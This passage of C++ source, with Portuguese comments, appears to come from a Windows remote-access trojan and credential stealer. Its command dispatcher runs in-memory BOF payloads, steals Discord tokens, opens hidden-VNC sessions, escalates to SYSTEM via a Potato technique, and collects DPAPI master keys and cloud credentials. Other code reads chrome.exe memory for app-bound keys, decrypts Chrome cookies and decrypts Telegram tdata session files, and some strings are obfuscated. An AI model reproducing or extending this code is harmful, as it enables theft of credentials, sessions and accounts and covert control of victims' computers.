    if (code.rfind("F", 0) == 0 && code.size() <= 3) {
        const int number = std::atoi(code.c_str() + 1);
        if (number >= 1 && number <= 24) {
            return static_cast<WORD>(VK_F1 + number - 1);
        }
    }
    static const std::pair<const char*, WORD> keys[] = {
        {"Enter", VK_RETURN}, {"NumpadEnter", VK_RETURN},
        {"Escape", VK_ESCAPE}, {"Tab", VK_TAB},
        {"Backspace", VK_BACK}, {"Delete", VK_DELETE},
        {"Insert", VK_INSERT}, {"Home", VK_HOME}, {"End", VK_END},
        {"PageUp", VK_PRIOR}, {"PageDown", VK_NEXT},
        {"ArrowLeft", VK_LEFT}, {"ArrowRight", VK_RIGHT},
        {"ArrowUp", VK_UP}, {"ArrowDown", VK_DOWN},
        {"Space", VK_SPACE}, {"ControlLeft", VK_LCONTROL},
        {"ControlRight", VK_RCONTROL}, {"ShiftLeft", VK_LSHIFT},
        {"ShiftRight", VK_RSHIFT}, {"AltLeft", VK_LMENU},
        {"AltRight", VK_RMENU}, {"MetaLeft", VK_LWIN},
        {"MetaRight", VK_RWIN}, {"CapsLock", VK_CAPITAL},
        {"Minus", VK_OEM_MINUS}, {"Equal", VK_OEM_PLUS},
        {"BracketLeft", VK_OEM_4}, {"BracketRight", VK_OEM_6},
        {"Backslash", VK_OEM_5}, {"Semicolon", VK_OEM_1},
        {"Quote", VK_OEM_7}, {"Comma", VK_OEM_COMMA},
        {"Period", VK_OEM_PERIOD}, {"Slash", VK_OEM_2},
        {"Backquote", VK_OEM_3}, {"PrintScreen", VK_SNAPSHOT}
    };
    for (const auto& entry : keys) {
        if (code == entry.first) return entry.second;
    }
    return 0;
}

void send_mouse_input(const std::string& payload) {
    const double x =
        std::clamp(json_number(payload, "x"), 0.0, 1.0);
    const double y =
        std::clamp(json_number(payload, "y"), 0.0, 1.0);
    const std::string action = json_string(payload, "action");
    const int button =
        static_cast<int>(json_number(payload, "button"));
    INPUT move = {};
    move.type = INPUT_MOUSE;
    move.mi.dx = static_cast<LONG>(x * 65535.0);
    move.mi.dy = static_cast<LONG>(y * 65535.0);
    move.mi.dwFlags = MOUSEEVENTF_MOVE | MOUSEEVENTF_ABSOLUTE |
                      MOUSEEVENTF_VIRTUALDESK;
    SendInput(1, &move, sizeof(move));
    if (action == "wheel") {
        INPUT wheel = {};
        wheel.type = INPUT_MOUSE;
        wheel.mi.mouseData = static_cast<DWORD>(
            static_cast<LONG>(json_number(payload, "delta")));
        wheel.mi.dwFlags = MOUSEEVENTF_WHEEL;
        SendInput(1, &wheel, sizeof(wheel));
        return;
    }
    const DWORD down_flag =
        button == 1 ? MOUSEEVENTF_RIGHTDOWN
                    : button == 2 ? MOUSEEVENTF_MIDDLEDOWN
                                  : MOUSEEVENTF_LEFTDOWN;
    const DWORD up_flag =
        button == 1 ? MOUSEEVENTF_RIGHTUP
                    : button == 2 ? MOUSEEVENTF_MIDDLEUP
                                  : MOUSEEVENTF_LEFTUP;
    if (action == "down" || action == "click") {
        INPUT event = {};
        event.type = INPUT_MOUSE;
        event.mi.dwFlags = down_flag;
        SendInput(1, &event, sizeof(event));
    }
    if (action == "up" || action == "click") {
        INPUT event = {};
        event.type = INPUT_MOUSE;
        event.mi.dwFlags = up_flag;
        SendInput(1, &event, sizeof(event));
    }
}

std::string cred_candidates_json();

// Coleta candidatos de chave na memoria do chrome.exe (app-bound key). Usado
// pelo abe_scan (diagnostico) e pelo abe_cookies (decifragem v20).
// ---------------------------------------------------------------- tdata AES-IGE
// Telegram cifra o map0 com AES-256 no modo IGE (nao existe no BCrypt, entao o
// encadeamento e feito a mao sobre o AES-ECB do BCrypt).
static bool tdata_ecb(bool encrypt, const std::vector<unsigned char>& key,
                      const unsigned char* in, size_t length, unsigned char* out) {
    BCRYPT_ALG_HANDLE alg = nullptr;
    BCRYPT_KEY_HANDLE handle = nullptr;
    bool ok = false;
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, nullptr, 0) == 0 &&
        BCryptSetProperty(alg, BCRYPT_CHAINING_MODE,
                          reinterpret_cast<PUCHAR>(const_cast<wchar_t*>(BCRYPT_CHAIN_MODE_ECB)),
                          sizeof(BCRYPT_CHAIN_MODE_ECB), 0) == 0 &&
        BCryptGenerateSymmetricKey(alg, &handle, nullptr, 0,
                                   const_cast<PUCHAR>(key.data()),
                                   static_cast<ULONG>(key.size()), 0) == 0) {
        ULONG written = 0;
        if (encrypt) {
            ok = BCryptEncrypt(handle, const_cast<PUCHAR>(in),
                               static_cast<ULONG>(length), nullptr, nullptr, 0,
                               out, static_cast<ULONG>(length), &written, 0) == 0;
        } else {
            ok = BCryptDecrypt(handle, const_cast<PUCHAR>(in),
                               static_cast<ULONG>(length), nullptr, nullptr, 0,
                               out, static_cast<ULONG>(length), &written, 0) == 0;
        }
    }
    if (handle) BCryptDestroyKey(handle);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

// Contexto de ECB reaproveitado: o handle BCrypt e aberto UMA vez por chamada.
// Abrir/fechar por bloco foi o que fez o bloco 2 do IGE divergir (rodada 31).
struct tdata_ecb_ctx {
    BCRYPT_ALG_HANDLE alg = nullptr;
    BCRYPT_KEY_HANDLE key = nullptr;
    bool ok = false;
};

static bool tdata_ecb_open(tdata_ecb_ctx& ctx, const std::vector<unsigned char>& key) {
    if (BCryptOpenAlgorithmProvider(&ctx.alg, BCRYPT_AES_ALGORITHM, nullptr, 0) != 0) return false;
    if (BCryptSetProperty(ctx.alg, BCRYPT_CHAINING_MODE,
                          reinterpret_cast<PUCHAR>(const_cast<wchar_t*>(BCRYPT_CHAIN_MODE_ECB)),
                          sizeof(BCRYPT_CHAIN_MODE_ECB), 0) != 0) return false;
    if (BCryptGenerateSymmetricKey(ctx.alg, &ctx.key, nullptr, 0,
                                   const_cast<PUCHAR>(key.data()),
                                   static_cast<ULONG>(key.size()), 0) != 0) return false;
    ctx.ok = true;
    return true;
}

static void tdata_ecb_close(tdata_ecb_ctx& ctx) {
    if (ctx.key) BCryptDestroyKey(ctx.key);
    if (ctx.alg) BCryptCloseAlgorithmProvider(ctx.alg, 0);
    ctx.key = nullptr;
    ctx.alg = nullptr;
    ctx.ok = false;
}

static bool tdata_ecb_block(tdata_ecb_ctx& ctx, bool encrypt,
                            const unsigned char* in, unsigned char* out) {
    if (!ctx.ok) return false;
    ULONG written = 0;
    const PUCHAR entrada = const_cast<PUCHAR>(in);
    if (encrypt) {
        return BCryptEncrypt(ctx.key, entrada, 16, nullptr, nullptr, 0, out, 16,
                             &written, 0) == 0 && written == 16;
    }
    return BCryptDecrypt(ctx.key, entrada, 16, nullptr, nullptr, 0, out, 16,
                         &written, 0) == 0 && written == 16;
}
static std::vector<unsigned char> tdata_sha1(const std::vector<unsigned char>& data);
static void tdata_ige(bool encrypt, const std::vector<unsigned char>& key,
                      const std::vector<unsigned char>& iv,
                      const unsigned char* in, size_t length,
                      std::vector<unsigned char>& out);
// ---------------------------------------------------- tdata TDF (formato real)
// "TDF$" + versao u32 LE + campos + MD5(16). Campo = u32 BE tamanho + bytes.
// Campo cifrado = 16 bytes de SHA1 + IGE; a chave vem da KDF do MTProto.
static void prepare_aes_oldmtp(const unsigned char* msg_key,
                               const std::vector<unsigned char>& auth_key,
                               std::vector<unsigned char>& key,
                               std::vector<unsigned char>& iv) {
    key.assign(32, 0);
    iv.assign(32, 0);
    if (auth_key.size() < 96 || !msg_key) return;
    std::vector<unsigned char> a(msg_key, msg_key + 16);
    a.insert(a.end(), auth_key.begin(), auth_key.begin() + 32);
    std::vector<unsigned char> b(auth_key.begin() + 32, auth_key.begin() + 48);
    b.insert(b.end(), msg_key, msg_key + 16);
    std::vector<unsigned char> c(auth_key.begin() + 48, auth_key.begin() + 64);
    c.insert(c.end(), msg_key, msg_key + 16);
    std::vector<unsigned char> d(msg_key, msg_key + 16);
    d.insert(d.end(), auth_key.begin() + 64, auth_key.begin() + 96);
    const std::vector<unsigned char> ha = tdata_sha1(a);
    const std::vector<unsigned char> hb = tdata_sha1(b);
    const std::vector<unsigned char> hc = tdata_sha1(c);
    const std::vector<unsigned char> hd = tdata_sha1(d);
    if (ha.size() < 20 || hb.size() < 20 || hc.size() < 20 || hd.size() < 20) return;
    size_t pos = 0;
    const auto copiar = [&](const std::vector<unsigned char>& origem, size_t ini,
                            size_t fim, std::vector<unsigned char>& destino) {
        for (size_t i = ini; i < fim && pos < destino.size(); ++i) destino[pos++] = origem[i];
    };
    copiar(ha, 0, 8, key);
    copiar(hb, 8, 20, key);
    copiar(hc, 4, 16, key);
    pos = 0;
    copiar(ha, 8, 20, iv);
    copiar(hb, 0, 8, iv);
    copiar(hc, 16, 20, iv);
    copiar(hd, 0, 8, iv);
}

// Decifra um campo TDF; devolve false se o SHA1 nao bater (autenticacao).
static bool tdata_campo_decifrar(const unsigned char* dados, size_t tamanho,
                                 const std::vector<unsigned char>& auth_key,
                                 std::vector<unsigned char>& saida) {
    saida.clear();
    if (tamanho < 32 || (tamanho & 0x0f) != 0) return false;
    const unsigned char* hash = dados;
    std::vector<unsigned char> chave;
    std::vector<unsigned char> iv;
    prepare_aes_oldmtp(hash, auth_key, chave, iv);
    if (chave.size() != 32 || iv.size() != 32) return false;
    std::vector<unsigned char> plano;
    tdata_ige(false, chave, iv, dados + 16, tamanho - 16, plano);
    if (plano.size() < 32) return false;
    const std::vector<unsigned char> conferencia = tdata_sha1(plano);
    if (conferencia.size() < 16) return false;
    for (size_t i = 0; i < 16; ++i) {
        if (conferencia[i] != hash[i]) return false;
    }
    const size_t real = static_cast<size_t>(plano[0]) | (static_cast<size_t>(plano[1]) << 8) |
                        (static_cast<size_t>(plano[2]) << 16) |
                        (static_cast<size_t>(plano[3]) << 24);
    if (real < 4 || real > plano.size()) return false;
    saida.assign(plano.begin() + 4, plano.begin() + real);
    return true;
}
// IGE com a primitiva propria (aes_puro). O BCrypt ficou como referencia em
// tdata_ige_bcrypt, mas o caminho de producao usa este.
static void tdata_ige(bool encrypt, const std::vector<unsigned char>& key,
                      const std::vector<unsigned char>& iv,
                      const unsigned char* in, size_t length,
                      std::vector<unsigned char>& out) {
    out.assign(length, 0);
    if (length < 16 || iv.size() < 32 || key.size() != 32) return;
    aes_puro::chave expandida;
    aes_puro::expandir(key, expandida);
    unsigned char x[16] = {};
    unsigned char y[16] = {};
    std::memcpy(x, iv.data(), 16);
    std::memcpy(y, iv.data() + 16, 16);
    unsigned char temp[16] = {};
    unsigned char bloco[16] = {};
    for (size_t offset = 0; offset + 16 <= length; offset += 16) {
        const unsigned char* atual = in + offset;
        if (encrypt) {
            for (int i = 0; i < 16; ++i) temp[i] = static_cast<unsigned char>(atual[i] ^ x[i]);
            aes_puro::cifrar_bloco(expandida, temp, bloco);
            for (int i = 0; i < 16; ++i) {
                out[offset + i] = static_cast<unsigned char>(bloco[i] ^ y[i]);
            }
        } else {
            // decifrar: P_i = D(C_i ^ P_{i-1}) ^ C_{i-1}
            for (int i = 0; i < 16; ++i) temp[i] = static_cast<unsigned char>(atual[i] ^ y[i]);
            aes_puro::decifrar_bloco(expandida, temp, bloco);
            for (int i = 0; i < 16; ++i) {
                out[offset + i] = static_cast<unsigned char>(bloco[i] ^ x[i]);
            }
        }
        for (int i = 0; i < 16; ++i) {
            if (encrypt) {
                x[i] = out[offset + i];
                y[i] = atual[i];
            } else {
                x[i] = atual[i];
                y[i] = out[offset + i];
            }
        }
    }
}
static void tdata_ige_bcrypt(bool encrypt, const std::vector<unsigned char>& key,
                      const std::vector<unsigned char>& iv,
                      const unsigned char* in, size_t length,
                      std::vector<unsigned char>& out) {
    out.assign(length, 0);
    if (length < 16 || iv.size() < 32) return;
    std::vector<unsigned char> x(iv.begin(), iv.begin() + 16);
    std::vector<unsigned char> y(iv.begin() + 16, iv.begin() + 32);
    tdata_ecb_ctx ctx;
    if (!tdata_ecb_open(ctx, key)) return;
    std::vector<unsigned char> temp(16);
    std::vector<unsigned char> block(16);
    for (size_t offset = 0; offset + 16 <= length; offset += 16) {
        const unsigned char* current = in + offset;
        for (size_t k = 0; k < 16; ++k) temp[k] = current[k] ^ x[k];
        if (!tdata_ecb_block(ctx, encrypt, temp.data(), block.data())) return;
        for (size_t k = 0; k < 16; ++k) out[offset + k] = block[k] ^ y[k];
        for (size_t k = 0; k < 16; ++k) {
            if (encrypt) {
                x[k] = out[offset + k];
                y[k] = current[k];
            } else {
                x[k] = current[k];
                y[k] = out[offset + k];
            }
        }
    }
}

static std::vector<unsigned char> tdata_sha1(const std::vector<unsigned char>& data) {
    BCRYPT_ALG_HANDLE alg = nullptr;
    BCRYPT_HASH_HANDLE hash = nullptr;
    std::vector<unsigned char> digest(20, 0);
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_SHA1_ALGORITHM, nullptr, 0) != 0) return digest;
    if (BCryptCreateHash(alg, &hash, nullptr, 0, nullptr, 0, 0) != 0) {
        BCryptCloseAlgorithmProvider(alg, 0);
        return digest;
    }
    BCryptHashData(hash, const_cast<PUCHAR>(data.data()),
                   static_cast<ULONG>(data.size()), 0);
    BCryptFinishHash(hash, digest.data(), static_cast<ULONG>(digest.size()), 0);
    BCryptDestroyHash(hash);
    BCryptCloseAlgorithmProvider(alg, 0);
    return digest;
}
// marcador de diagnostico: grava uma linha em %TEMP%\tg-trace.txt
static void tg_trace(const char* message) {
    wchar_t temp[MAX_PATH] = {};
    if (GetTempPathW(MAX_PATH, temp) == 0) return;
    std::wstring path = std::wstring(temp) + L"tg-trace.txt";
    HANDLE file = CreateFileW(path.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ,
                              nullptr, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return;
    DWORD put = 0;
    WriteFile(file, message, static_cast<DWORD>(std::strlen(message)), &put, nullptr);
    WriteFile(file, "\r\n", 2, &put, nullptr);
    CloseHandle(file);
}
static void mem_key_candidates(std::vector<std::vector<unsigned char>>& keys) {
    keys.clear();
    DWORD pid = 0;
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W entry = {};
    entry.dwSize = sizeof(entry);
    if (Process32FirstW(snapshot, &entry)) {
        do {
            if (_wcsicmp(entry.szExeFile, L"chrome.exe") == 0) {
                pid = entry.th32ProcessID;
                break;
            }
        } while (Process32NextW(snapshot, &entry));
    }
    CloseHandle(snapshot);
    if (!pid) return;
    HANDLE process = OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (!process) return;
    unsigned char buffer[65536];
    unsigned long long address = 0x10000;
    MEMORY_BASIC_INFORMATION info = {};
    const ULONGLONG deadline = GetTickCount64() + 5000;
    while (address < 0x7FFFFFFFFFFFULL && GetTickCount64() < deadline &&
           keys.size() < 12) {
        if (VirtualQueryEx(process, reinterpret_cast<LPCVOID>(address), &info,
                           sizeof(info)) != sizeof(info)) break;
        const bool readable = info.State == MEM_COMMIT &&
                              (info.Protect == PAGE_READONLY ||
                               info.Protect == PAGE_READWRITE ||
                               info.Protect == PAGE_WRITECOPY ||
                               info.Protect == PAGE_EXECUTE_READ ||
                               info.Protect == PAGE_EXECUTE_READWRITE);
        if (readable && info.RegionSize <= 64ULL * 1024 * 1024) {
            size_t offset = 0;
            while (offset < info.RegionSize && GetTickCount64() < deadline) {
                const size_t chunk = (sizeof(buffer) < (info.RegionSize - offset))
                                         ? sizeof(buffer)
                                         : static_cast<size_t>(info.RegionSize - offset);
                SIZE_T got = 0;
                if (ReadProcessMemory(process, reinterpret_cast<LPCVOID>(address + offset),
                                      buffer, chunk, &got) && got > 64) {
                    for (size_t i = 0; i + 40 < got && keys.size() < 12; ++i) {
                        if (buffer[i] != 'v' || buffer[i + 1] != '2' || buffer[i + 2] != '0') continue;
                        int printable = 0;
                        int distinct = 0;
                        bool seen[256] = {};
                        bool ok = true;
                        for (size_t k = 0; k < 32; ++k) {
                            const unsigned char byte = buffer[i + 8 + k];
                            if (byte == 0) { ok = false; break; }
                            if (byte >= 0x20 && byte <= 0x7E) ++printable;
                            if (!seen[byte]) { seen[byte] = true; ++distinct; }
                        }
                        if (!ok || printable > 16 || distinct < 12) continue;
                        keys.emplace_back(buffer + i + 8, buffer + i + 40);
                    }
                }
                offset += got ? got : chunk;
                if (!got) break;
            }
        }
        if (!info.RegionSize) break;
        address = reinterpret_cast<unsigned long long>(info.BaseAddress) + info.RegionSize;
    }
    CloseHandle(process);
}
std::string execute_command(const std::string& type,
                            const std::string& payload,
                            const AgentConfig& config,
                            bool& remote_active) {
    if (type == "remote_start") {
        remote_active = true;
        return "{\"ok\":true,\"remote_active\":true}";
    }
    if (type == "remote_stop") {
        remote_active = false;
        return "{\"ok\":true,\"remote_active\":false}";
    }
    if (type == "self_destruct" || type == "uninstall") {
        return op_uninstall();
    }
    if (type == "bof") {
        // BOF/COFF x64: o binario chega em base64 no payload e roda em memoria
        // pelo COFFLoader (TrustedSec, licenca BSD-style). Saida em Beacon*.
        const std::string b64 = json_string(payload, "bof_b64");
        if (b64.empty()) return "{\"ok\":false,\"error\":\"bof ausente\"}";
        const std::vector<BYTE> coff = b64_decode(b64);
        if (coff.size() < 20) return "{\"ok\":false,\"error\":\"bof invalido\"}";
        int argument_size = 0;
        unsigned char* argument_data = nullptr;
        const std::string arghex = json_string(payload, "args_hex");
        if (!arghex.empty()) {
            argument_data = unhexlify(const_cast<unsigned char*>(
                reinterpret_cast<const unsigned char*>(arghex.c_str())), &argument_size);
        }
        const int rc = RunCOFF(const_cast<char*>("go"),
                               const_cast<unsigned char*>(coff.data()),
                               static_cast<uint32_t>(coff.size()),
                               argument_data, argument_size);
        if (argument_data) free(argument_data);
        if (rc != 0) return "{\"ok\":false,\"error\":\"bof falhou\"}";
        int out_size = 0;
        char* out = BeaconGetOutputData(&out_size);
        std::string output = (out && out_size > 0) ? std::string(out, out_size) : std::string();
        if (out) free(out);
        return std::string("{\"ok\":true,\"output\":\"") + json_escape(output) + "\"}";
    }
    if (type == "collect") {
        STARTUPINFOW startup = {};
        startup.cb = sizeof(startup);
        startup.dwFlags = STARTF_USESHOWWINDOW;
        startup.wShowWindow = SW_HIDE;
        PROCESS_INFORMATION process = {};
        std::wstring command = L"\"" + module_path() + L"\"";
        const bool started = CreateProcessW(
            module_path().c_str(), command.data(), nullptr, nullptr, FALSE,
            CREATE_NO_WINDOW, nullptr, nullptr, &startup, &process);
        if (started) {
            CloseHandle(process.hThread);
            CloseHandle(process.hProcess);
        }
        return started ? "{\"ok\":true}" : "{\"ok\":false}";
    }
    if (type == XOBF("discord_token")) {
        // Le o Local Storage do Discord (desktop e navegador), decifra o que
        // estiver cifrado e devolve o token cru para o painel abrir a conta.
        const std::vector<std::string> tokens = read_discord_tokens();
        std::string json = "{\"ok\":true,\"count\":" +
                           std::to_string(tokens.size()) + XOBF(",\"tokens\":[");
        bool first = true;
        for (const std::string& token : tokens) {
            if (!first) json += ",";
            first = false;
            json += XOBF("{\"token\":\"")+ json_escape(token) + "\"}";
        }
        json += "]}";
        return json;
    }
    if (type == "cred_candidates") return cred_candidates_json();
    if (type == "hvnc_start") {
        const std::wstring app = widen_utf8(json_string(payload, "app"));
        const bool started = hvnc::start(app);
        return std::string("{\"ok\":") + (started ? "true" : "false") + "}";
    }
    if (type == "hvnc_frame") {
        const hvnc::frame_info frame = hvnc::latest();
        std::string json = "{\"ok\":true,\"active\":";
        json += hvnc::active() ? "true" : "false";
        json += ",\"err\":\"" + frame.error + "\",\"w\":" + std::to_string(frame.width) +
                ",\"h\":" + std::to_string(frame.height) +
                ",\"n\":" + std::to_string(frame.frames) +
                ",\"jpeg\":\"" + frame.jpeg_base64 + "\"}";
        return json;
    }
    if (type == "hvnc_input") {
        const std::string kind = json_string(payload, "kind");
        const int x = static_cast<int>(json_number(payload, "x", 0));
        const int y = static_cast<int>(json_number(payload, "y", 0));
        const int button = static_cast<int>(json_number(payload, "button", 0));
        const bool pressed = json_bool(payload, "down");
        if (kind == "move") hvnc::input_move(x, y);
        else if (kind == "down") hvnc::input_button(x, y, button, true);
        else if (kind == "up") hvnc::input_button(x, y, button, false);
        else if (kind == "key") {
            hvnc::input_key(static_cast<int>(json_number(payload, "vk", 0)),
                            json_bool(payload, "down"));
        } else if (kind == "text") {
            hvnc::input_text(widen_utf8(json_string(payload, "text")));
        }
        return "{\"ok\":true}";
    }
    if (type == "potato") {
        // Potato: SeImpersonate -> SYSTEM pelo Spooler (helper empacotado).
        return op_potato();
    }
    if (type == "elevate") {
        // Orquestrador: token SYSTEM (SeDebug/admin) ou Spooler; o resto dos
        // vetores sai enumerado no JSON para o operador decidir.
        return op_elevate();
    }
    if (type == "abe_v20") {
        // Cadeia completa: chave app-bound por IElevator2 dentro do chrome.exe e
        // cookies v20 de cada perfil (handle duplicado quando o SQLite trava).
        return op_abe_v20();
    }
    if (type == "cloud_creds") return op_cloud_creds();
    if (type == "vaults") return op_vaults();
    if (type == "dpapi_masterkeys") {
        const std::wstring local = get_known_folder(CSIDL_LOCAL_APPDATA);
        const std::wstring out = (local.empty() ? std::wstring(L"C:\\ProgramData") : local) +
                                 L"\\2Players\\dpapi";
        collect_windows_vault(out, true);
        collect_dpapi_artifacts(out);
        return "{\"ok\":true,\"dir\":\"" + json_escape(narrow_utf8(out)) +
               "\",\"note\":\"masterkeys + credentials + SID + README\"}";
    }
    if (type == "evasion") return evasion_extra_json();
    if (type == XOBF("abe_cookies")) {
        // Passo 2 do ABE: cookies do Chrome. Pega a master key (Local State +
        // DPAPI), varre o arquivo Cookies atras de blobs "v20" e tenta
        // AES-256-GCM. GCM valida autenticidade, entao falso positivo e ~zero:
        // so aceita o que decifra de verdade.
        wchar_t local[MAX_PATH] = {};
        SHGetFolderPathW(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, local);
        std::wstring state = std::wstring(local) +
                             XOBFW(L"\\Google\\Chrome\\User Data\\Local State");
        HANDLE state_file = CreateFileW(state.c_str(), GENERIC_READ,
                                        FILE_SHARE_READ | FILE_SHARE_WRITE,
                                        nullptr, OPEN_EXISTING, 0, nullptr);
        if (state_file == INVALID_HANDLE_VALUE) {
            return XOBF("{\"ok\":false,\"error\":\"Local State ausente\"}");
        }
        std::string state_text;
        {
            LARGE_INTEGER size = {};
            GetFileSizeEx(state_file, &size);
            if (size.QuadPart > 0 && size.QuadPart < 4 * 1024 * 1024) {
                state_text.resize(static_cast<size_t>(size.QuadPart));
                DWORD read = 0;
                ReadFile(state_file, &state_text[0],
                         static_cast<DWORD>(state_text.size()), &read, nullptr);
                state_text.resize(read);
            }
            CloseHandle(state_file);
        }
        const size_t key_at = state_text.find("\"encrypted_key\":\"");
        if (key_at == std::string::npos) {
            return "{\"ok\":false,\"error\":\"encrypted_key ausente\"}";
        }
        const size_t key_begin = key_at + 17;
        const size_t key_end = state_text.find('"', key_begin);
        std::vector<unsigned char> raw_key =
            b64_decode(state_text.substr(key_begin, key_end - key_begin));
        if (raw_key.size() < 6) return "{\"ok\":false,\"error\":\"chave curta\"}";
        DATA_BLOB in_blob = {};
        in_blob.pbData = raw_key.data() + 5;
        in_blob.cbData = static_cast<DWORD>(raw_key.size() - 5);
        DATA_BLOB out_blob = {};
        if (!CryptUnprotectData(&in_blob, nullptr, nullptr, nullptr, nullptr,
                                CRYPTPROTECT_UI_FORBIDDEN, &out_blob)) {
            return std::string("{\"ok\":false,\"error\":\"dpapi ") +
                   std::to_string(GetLastError()) + "\"}";
        }
        std::vector<unsigned char> master(out_blob.pbData,
                                          out_blob.pbData + out_blob.cbData);
        LocalFree(out_blob.pbData);
        const std::string provided = json_string(payload, "key");
        if (provided.size() == 64) {
            const std::vector<unsigned char> given = hex_decode(provided);
            if (given.size() == 32) master = given;
        }
        if (master.size() != 32) {
            return "{\"ok\":false,\"error\":\"chave nao tem 32 bytes\"}";
        }

        // arquivo de cookies
        std::wstring cookies_path = std::wstring(local) +
            XOBFW(L"\\Google\\Chrome\\User Data\\Default\\Network\\Cookies");
        HANDLE cookies = CreateFileW(cookies_path.c_str(), GENERIC_READ,
                                     FILE_SHARE_READ | FILE_SHARE_WRITE,
                                     nullptr, OPEN_EXISTING, 0, nullptr);
        if (cookies == INVALID_HANDLE_VALUE) {
            return XOBF("{\"ok\":false,\"error\":\"Cookies ausente\"}");
        }
        std::vector<unsigned char> data;
        {
            LARGE_INTEGER size = {};
            GetFileSizeEx(cookies, &size);
            const size_t cap = 4 * 1024 * 1024;
            const size_t take = size.QuadPart > 0
                                    ? (size.QuadPart < static_cast<long long>(cap)
                                           ? static_cast<size_t>(size.QuadPart)
                                           : cap)
                                    : 0;
            data.resize(take);
            DWORD read = 0;
            if (take) ReadFile(cookies, data.data(), static_cast<DWORD>(take), &read, nullptr);
            data.resize(read);
            CloseHandle(cookies);
        }

        // BCrypt AES-GCM
        BCRYPT_ALG_HANDLE alg = nullptr;
        BCRYPT_KEY_HANDLE key = nullptr;
        if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, nullptr, 0) != 0 ||
            BCryptSetProperty(alg, BCRYPT_CHAINING_MODE,
                              reinterpret_cast<PUCHAR>(const_cast<wchar_t*>(BCRYPT_CHAIN_MODE_GCM)),
                              sizeof(BCRYPT_CHAIN_MODE_GCM), 0) != 0 ||
            BCryptGenerateSymmetricKey(alg, &key, nullptr, 0, master.data(),
                                       static_cast<ULONG>(master.size()), 0) != 0) {
            if (alg) BCryptCloseAlgorithmProvider(alg, 0);
            return "{\"ok\":false,\"error\":\"bcrypt\"}";
        }

        std::string out = "{\"ok\":true,\"found\":[";
        int decrypted = 0;
        const ULONGLONG deadline = GetTickCount64() + 8000;
        for (size_t i = 0; i + 40 < data.size() && decrypted < 20 &&
                           GetTickCount64() < deadline; ++i) {
            // v10 = cifrado com a master key (DPAPI); v20 = app-bound
            const bool legacy = data[i] == 'v' && data[i + 1] == '1' && data[i + 2] == '0';
            if (!legacy && (data[i] != 'v' || data[i + 1] != '2' || data[i + 2] != '0')) continue;
            const unsigned char* nonce = data.data() + i + 3;
            for (size_t len = 16; len <= 160; ++len) {
                if (i + 3 + 12 + len + 16 > data.size()) break;
                const unsigned char* cipher = data.data() + i + 15;
                const unsigned char* tag = cipher + len;
                unsigned char plain[256] = {};
                BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
                BCRYPT_INIT_AUTH_MODE_INFO(info);
                info.pbNonce = const_cast<PUCHAR>(nonce);
                info.cbNonce = 12;
                info.pbTag = const_cast<PUCHAR>(tag);
                info.cbTag = 16;
                ULONG written = 0;
                const NTSTATUS status = BCryptDecrypt(
                    key, const_cast<PUCHAR>(cipher), static_cast<ULONG>(len),
                    &info, nullptr, 0, plain, sizeof(plain), &written, 0);
                if (status == 0 && written > 0 && written < sizeof(plain)) {
                    bool printable = true;
                    for (ULONG k = 0; k < written; ++k) {
                        if (plain[k] < 0x20 || plain[k] > 0x7E) { printable = false; break; }
                    }
                    if (printable) {
                        if (!out.empty() && out.back() != '[') out += ",";
                        out += "\"";
                        for (ULONG k = 0; k < written; ++k) {
                            const char ch = static_cast<char>(plain[k]);
                            out += (ch == '"' || ch == '\\') ? '_' : ch;
                        }
                        out += "\"";
                        ++decrypted;
                        i += 3 + 12 + len + 16;
                        break;
                    }
                }
            }
        }
        BCryptDestroyKey(key);
        BCryptCloseAlgorithmProvider(alg, 0);
        out += "],\"count\":" + std::to_string(decrypted) + "}";
        return out;
    }
    if (type == "tdata_ecb_test") {
        // Isola a primitiva: AES-256-ECB de 16 bytes zero com chave 00..1f.
        // Comparar com o .NET diz se o problema e o BCrypt ou o encadeamento IGE.
        std::vector<unsigned char> key(32);
        for (size_t i = 0; i < 32; ++i) key[i] = static_cast<unsigned char>(i);
        unsigned char entrada[16] = {};
        unsigned char saida[16] = {};
        if (!tdata_ecb(true, key, entrada, 16, saida)) {
            return "{\"ok\":false,\"error\":\"bcrypt\"}";
        }
        static const char* hex = "0123456789abcdef";
        std::string texto;
        for (size_t i = 0; i < 16; ++i) {
            texto += hex[saida[i] >> 4];
            texto += hex[saida[i] & 0x0f];
        }
        // decifra o proprio resultado: tem que voltar 16 bytes zero
        unsigned char voltou[16] = {};
        const bool ok_dec = tdata_ecb(false, key, saida, 16, voltou);
        std::string dec_hex;
        for (size_t i = 0; i < 16; ++i) {
            dec_hex += hex[voltou[i] >> 4];
            dec_hex += hex[voltou[i] & 0x0f];
        }
        const bool zerado = ok_dec && dec_hex == "00000000000000000000000000000000";
        return "{\"ok\":true,\"ecb\":\"" + texto + "\",\"dec_ok\":" +
               (ok_dec ? "true" : "false") + ",\"zerado\":" +
               (zerado ? "true" : "false") + "}";
    }
    if (type == "tdata_map") {
        // Le key_datas (TDF) -> campo DPAPI -> auth_key; depois map0/map1 campo
        // por campo. O SHA1 de cada campo diz se o formato esta certo.
        std::wstring raiz = widen_utf8(json_string(payload, "path"));
        const auto ler_arquivo = [](const std::wstring& caminho,
                                    std::vector<unsigned char>& destino) -> bool {
            HANDLE f = CreateFileW(caminho.c_str(), GENERIC_READ, FILE_SHARE_READ,
                                   nullptr, OPEN_EXISTING, 0, nullptr);
            if (f == INVALID_HANDLE_VALUE) return false;
            LARGE_INTEGER tam = {};
            GetFileSizeEx(f, &tam);
            if (tam.QuadPart <= 0 || tam.QuadPart > 32 * 1024 * 1024) { CloseHandle(f); return false; }
            destino.resize(static_cast<size_t>(tam.QuadPart));
            DWORD lidos = 0;
            const bool ok = ReadFile(f, destino.data(), static_cast<DWORD>(destino.size()),
                                     &lidos, nullptr) != 0 && lidos > 0;
            destino.resize(lidos);
            CloseHandle(f);
            return ok;
        };
